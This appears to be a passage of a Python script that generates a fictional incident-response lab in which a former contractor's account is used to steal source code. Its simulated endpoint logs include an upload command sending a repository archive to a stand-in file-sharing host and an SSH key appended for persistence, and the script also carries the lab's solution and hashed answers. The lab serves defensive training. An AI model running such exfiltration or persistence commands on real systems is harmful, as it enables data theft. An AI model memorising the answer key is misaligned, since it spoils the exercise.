"""Checks the *form* of incident_report.md: every section present and filled, a timeline of at
least five timestamped lines, evidence that cites sources, and a detection section that contains
a rule. It cannot judge whether your conclusions are right: the checkpoints and the debrief do."""
import re, sys
p = sys.argv[1] if len(sys.argv) > 1 else "incident_report.md"
text = open(p, encoding="utf-8").read()
need = ["Summary", "Classification", "Timeline (UTC)", "Affected assets and accounts", "Initial access and root cause",
        "Evidence", "Containment", "Eradication and recovery", "Detection", "Lessons learned"]
parts = re.split(r"^## ", text, flags=re.M)
body = {s.split("\n", 1)[0].strip(): re.sub(r"<!--.*?-->", "", s.split("\n", 1)[1] if "\n" in s else "", flags=re.S).strip() for s in parts[1:]}
ok = True
for n in need:
    filled = body.get(n, "")
    good = len(filled) >= 20
    print(f"{'ok ' if good else 'MISSING'}  {n}")
    ok &= good
tl = [l for l in body.get("Timeline (UTC)", "").splitlines() if re.match(r"\s*[-*]?\s*\d{2}:\d{2}(:\d{2})?", l)]
print(f"{'ok ' if len(tl) >= 5 else 'MISSING'}  timeline lines with a time: {len(tl)} (need 5)")
cites = re.findall(r"(auth\.log|vpn\.log|edr\.jsonl|proxy\.log|dns\.log|alerts\.jsonl)", body.get("Evidence", ""))
print(f"{'ok ' if len(set(cites)) >= 3 else 'MISSING'}  evidence cites {len(set(cites))} different sources (need 3)")
rule = re.search(r"^\s*(where|count by)\s", body.get("Detection", ""), flags=re.M)
print(f"{'ok ' if rule else 'MISSING'}  detection section contains a rule")
ok = ok and len(tl) >= 5 and len(set(cites)) >= 3 and bool(rule)
print("The report is complete in form." if ok else "Complete the sections marked MISSING.")
'''


def night_shift():
    rnd = random.Random(777)
    t0 = DAY + 86400 + 1 * 3600  # Tuesday 01:00
    vpn = [f"{hms(DAY + 86400 + rnd.randint(7 * 3600, 18 * 3600))} vpn-gw user={u} src=192.0.2.{rnd.randint(10, 60)} geo=office mfa=push-approved" for u in ["amina", "bilal", "chloe", "dmitri"] * 3]
    vpn.append(f"{hms(t0 + 120)} vpn-gw user=k.ndiaye src=203.0.113.150 geo=unusual-country mfa=push-approved (3 pushes in 40 s)")
    vpn.sort()
    auth = [f"{hms(DAY + 86400 + rnd.randint(8 * 3600, 17 * 3600))} build01 sshd: Accepted publickey for {u} from 10.8.0.{rnd.randint(10, 40)}" for u in ["amina", "bilal"] * 4]
    auth += [f"{hms(t0 + 300)} build01 sshd: Accepted password for k.ndiaye from 10.8.0.77",
             f"{hms(t0 + 3600 * 2 + 15)} build01 sshd: Accepted publickey for k.ndiaye from 10.8.0.77"]
    auth.sort()
    edr = [
        {"time": hms(t0 + 340), "host": "build01", "user": "k.ndiaye", "process": "sh", "cmdline": "id; hostname; ls /srv"},
        {"time": hms(t0 + 410), "host": "build01", "user": "k.ndiaye", "process": "sh", "cmdline": "echo ssh-ed25519 AAAA...training-key >> /home/k.ndiaye/.ssh/authorized_keys"},
        {"time": hms(t0 + 900), "host": "build01", "user": "k.ndiaye", "process": "tar", "cmdline": "tar czf /tmp/.cache.tgz /srv/git/payments-service"},
        {"time": hms(t0 + 960), "host": "build01", "user": "k.ndiaye", "process": "curl", "cmdline": "curl -s -T /tmp/.cache.tgz https://files.share-drop.example.invalid/u/7731"},
        {"time": hms(t0 + 1000), "host": "build01", "user": "k.ndiaye", "process": "rm", "cmdline": "rm /tmp/.cache.tgz"},
    ]
    for _ in range(10):
        edr.append({"time": hms(DAY + 86400 + rnd.randint(8 * 3600, 17 * 3600)), "host": rnd.choice(["build01", "ws-04"]), "user": rnd.choice(["amina", "bilal"]),
                    "process": rnd.choice(["git", "make", "docker"]), "cmdline": "(build activity)"})
    edr.sort(key=lambda e: e["time"])
    proxy = [f"{hms(t0 + 961)} build01 PUT https://files.share-drop.example.invalid/u/7731 201 bytes_out=48211932"]
    proxy += [f"{hms(DAY + 86400 + rnd.randint(8 * 3600, 17 * 3600))} {rnd.choice(['build01', 'ws-04'])} GET https://{rnd.choice(['registry', 'git', 'docs'])}.corp.example.invalid/ 200 bytes_out={rnd.randint(300, 4000)}" for _ in range(12)]
    proxy.sort()
    alerts = [{"id": "N1", "time": hms(t0 + 961), "rule": "Large upload to uncategorised site", "host": "build01", "severity": "low"}]
    hr = "HR note: k.ndiaye is a contractor whose contract ended on Friday; the account should have been disabled (ticket ACC-311, still open).\n"
    for name, content in (("vpn.log", "\n".join(vpn) + "\n"), ("auth.log", "\n".join(auth) + "\n"), ("edr.jsonl", jl(edr)),
                          ("proxy.log", "\n".join(proxy) + "\n"), ("alerts.jsonl", jl(alerts)), ("hr_note.txt", hr)):
        ev.write("sim-01", f"evidence/{name}", content)
    ev.write("sim-01", "incident_report.md", REPORT_TEMPLATE)
    ev.write("sim-01", "report_check.py", REPORT_CHECK)
    # The detection deliverable: authorized_keys changes by accounts that are not admins.
    def keys_events(prefix, seed, n_attack):
        r = random.Random(seed)
        out, n = [], 0
        def add(user, cmd, attack):
            nonlocal n
            n += 1
            out.append({"id": f"{prefix}{n:04d}", "ts": DAY + r.randint(0, 86000), "host": r.choice(["build01", "web01", "db01", "jump01"]),
                        "user": user, "role": "admin" if user in ("ops-ansible", "root") else ("contractor" if user.startswith("k.") or user.startswith("c-") else "staff"),
                        "file": "/home/" + user + "/.ssh/authorized_keys" if "authorized_keys" in cmd else "/var/log/x", "cmdline": cmd, "_attack": attack})
        for i in range(n_attack):
            u = r.choice(["k.ndiaye", "c-olsen", "bilal", "amina"])
            add(u, r.choice([f"echo ssh-ed25519 AAAA... >> /home/{u}/.ssh/authorized_keys", f"tee -a /home/{u}/.ssh/authorized_keys"]), True)
        for _ in range(30):
            add(r.choice(["ops-ansible", "root"]), "ansible: lineinfile /home/x/.ssh/authorized_keys", False)
        for _ in range(60):
            add(r.choice(["amina", "bilal", "k.ndiaye"]), r.choice(["cat ~/.ssh/authorized_keys", "ls -la ~/.ssh", "git pull"]), False)
        out.sort(key=lambda e: (e["ts"], e["id"]))
        return out
    flag = detection_sets("sim-01", keys_events("d", 11, 6), keys_events("t", 12, 9),
                          "where cmdline matches (>>|tee\\s+-a)\\s*\\S*authorized_keys\nwhere role != admin\n")
    ev.write("sim-01", "rule.txt", "title (your rule)\n")
    ev.write("sim-01", "README.txt",
             "Tuesday 07:00. One low-severity alert fired overnight (evidence/alerts.jsonl). You are the analyst on shift.\n"
             "evidence/ holds the VPN, SSH, endpoint and proxy logs and an HR note. All data is fictional.\n"
             "Deliverables:\n"
             "  1. Answer the case's checkpoints in the app.\n"
             "  2. incident_report.md: fill every section; python3 report_check.py checks its form.\n"
             "  3. rule.txt: a detection for what let the intruder come back, evaluated on dev.jsonl / test.jsonl:\n"
             "     python3 mdetect.py check rule.txt. Its completion code is the flag.\n")
    ev.lab(id="sim-01", title={"en": "Night shift: the contractor account", "fr": "Garde de nuit : le compte du prestataire"}, mode="unguided", level=7,
           skills=["logs", "soc", "detection", "networking"], tools=["jq", "python3"], minutes=60, domain="soc", env="synthetic",
           mixed=True, simulation=True, concepts=["incident_response", "account_lifecycle", "mfa_fatigue", "persistence", "exfiltration", "detection_rule"],
           objective={"en": "Investigate an unknown overnight event across VPN, SSH, endpoint and proxy logs; report it and write a detection.",
                      "fr": "Enquête sur un événement nocturne inconnu à travers VPN, SSH, poste et proxy ; rédige le rapport et une détection."},
           steps={}, hints={"en": ["Start from the only alert and walk backwards in time: what had to happen on that host before it?",
                                   "Who logged in to that host at night, from where, and how did they get onto the network?",
                                   "Something was added so the visitor would not need a password next time. Your rule should catch that change by non-admins."],
                            "fr": ["Pars de la seule alerte et remonte le temps : que fallait-il avant sur cette machine ?",
                                   "Qui s'est connecté à cette machine la nuit, d'où, et comment est-il entré sur le réseau ?",
                                   "Quelque chose a été ajouté pour ne plus avoir besoin de mot de passe. Ta règle doit attraper ce changement fait par des non-admins."]},
           solution={"en": f"01:02 a VPN sign-in for k.ndiaye from 203.0.113.150 (unusual country) after three MFA pushes in 40 s (push fatigue); the HR note says this contractor left on Friday and the account was never disabled. 01:05 SSH with a password to build01; 01:06 reconnaissance; 01:06:50 a key appended to ~/.ssh/authorized_keys (persistence: the 03:00 login uses that key); 01:15 tar of /srv/git/payments-service; 01:16 upload of 48 MB to files.share-drop.example.invalid (the only alert, rated low). Classification: unauthorised access with a stale account → data exfiltration of source code; severity high. Containment: disable k.ndiaye, remove the key, block the destination, revoke VPN sessions; recovery: rotate secrets present in the repository; lessons: offboarding, MFA number matching, alert severity for large uploads from servers. Detection: where cmdline matches (>>|tee\\s+-a)\\s*\\S*authorized_keys + where role != admin.",
                     "fr": "01:02 connexion VPN de k.ndiaye depuis 203.0.113.150 (pays inhabituel) après trois notifications MFA en 40 s (fatigue MFA) ; la note RH dit que ce prestataire est parti vendredi et que le compte n'a jamais été désactivé. 01:05 SSH par mot de passe sur build01 ; reconnaissance ; une clé ajoutée à ~/.ssh/authorized_keys (persistance : la connexion de 03:00 utilise cette clé) ; tar de /srv/git/payments-service ; envoi de 48 Mo vers files.share-drop.example.invalid (la seule alerte, notée basse). Classification : accès non autorisé avec un compte périmé → exfiltration de code source ; gravité haute. Confinement : désactiver k.ndiaye, retirer la clé, bloquer la destination, révoquer les sessions VPN ; reprise : changer les secrets du dépôt ; leçons : départs, MFA avec correspondance de nombre, gravité des gros envois depuis des serveurs."},
           flag=flag,
           stages=[{"id": "who", "q": {"en": "Which account did the intruder use?", "fr": "Quel compte l'intrus a-t-il utilisé ?"},
                    "answers_sha256": sorted({hashlib.sha256(a.encode()).hexdigest() for a in ("k.ndiaye",)})},
                   {"id": "keep", "q": {"en": "Which file gave them a way back in without a password? (full path)", "fr": "Quel fichier leur a donné un retour sans mot de passe ? (chemin complet)"},
                    "answers_sha256": sorted({hashlib.sha256(a.encode()).hexdigest() for a in ("/home/k.ndiaye/.ssh/authorized_keys", "~/.ssh/authorized_keys")})},
                   {"id": "where", "q": {"en": "Where did the data go? (host name)", "fr": "Où sont parties les données ? (nom d'hôte)"},
                    "answers_sha256": sorted({hashlib.sha256(a.encode()).hexdigest() for a in ("files.share-drop.example.invalid",)})}])


def main():
    for d in IDS:
        shutil.rmtree(os.path.join(ev.OUT, d), ignore_errors=True)
    alert_queue(); timeline(); ticket(); first_rule(); tune_rule(); beacon_hunt(); night_shift()
    cat_path = os.path.join(ev.ASSETS, "labs.json")
    cat = json.load(open(cat_path, encoding="utf-8"))
    labs = [m for m in cat["labs"] if m["id"] not in IDS]
    for m in ev.NEW:
        path = os.path.join(ev.ASSETS, "labs", f"{m['id']}.tar.gz")
        with open(path, "wb") as raw, gzip.GzipFile(filename="", mode="wb", fileobj=raw, mtime=0) as gz, \
                tarfile.open(fileobj=gz, mode="w", format=tarfile.GNU_FORMAT) as t:
            def clean(info):
                info.uid = info.gid = 0
                info.uname = info.gname = "root"
                info.mtime = 0
                return info
            t.add(os.path.join(ev.OUT, m["id"]), arcname=m["id"], filter=clean)
        m["archive"] = f"labs/{m['id']}.tar.gz"
        m["archive_sha256"] = hashlib.sha256(open(path, "rb").read()).hexdigest()
        m["size_kb"] = round(os.path.getsize(path) / 1024, 1)
        labs.append(m)
    labs.sort(key=lambda m: (m["level"], m["id"]))
    with open(cat_path, "w", encoding="utf-8") as fh:
        json.dump({"version": cat.get("version", 1), "labs": labs}, fh, ensure_ascii=False, indent=1)
    print(f"{len(ev.NEW)} SOC / detection labs; catalogue: {len(labs)} labs")


if __name__ == "__main__":
    main()
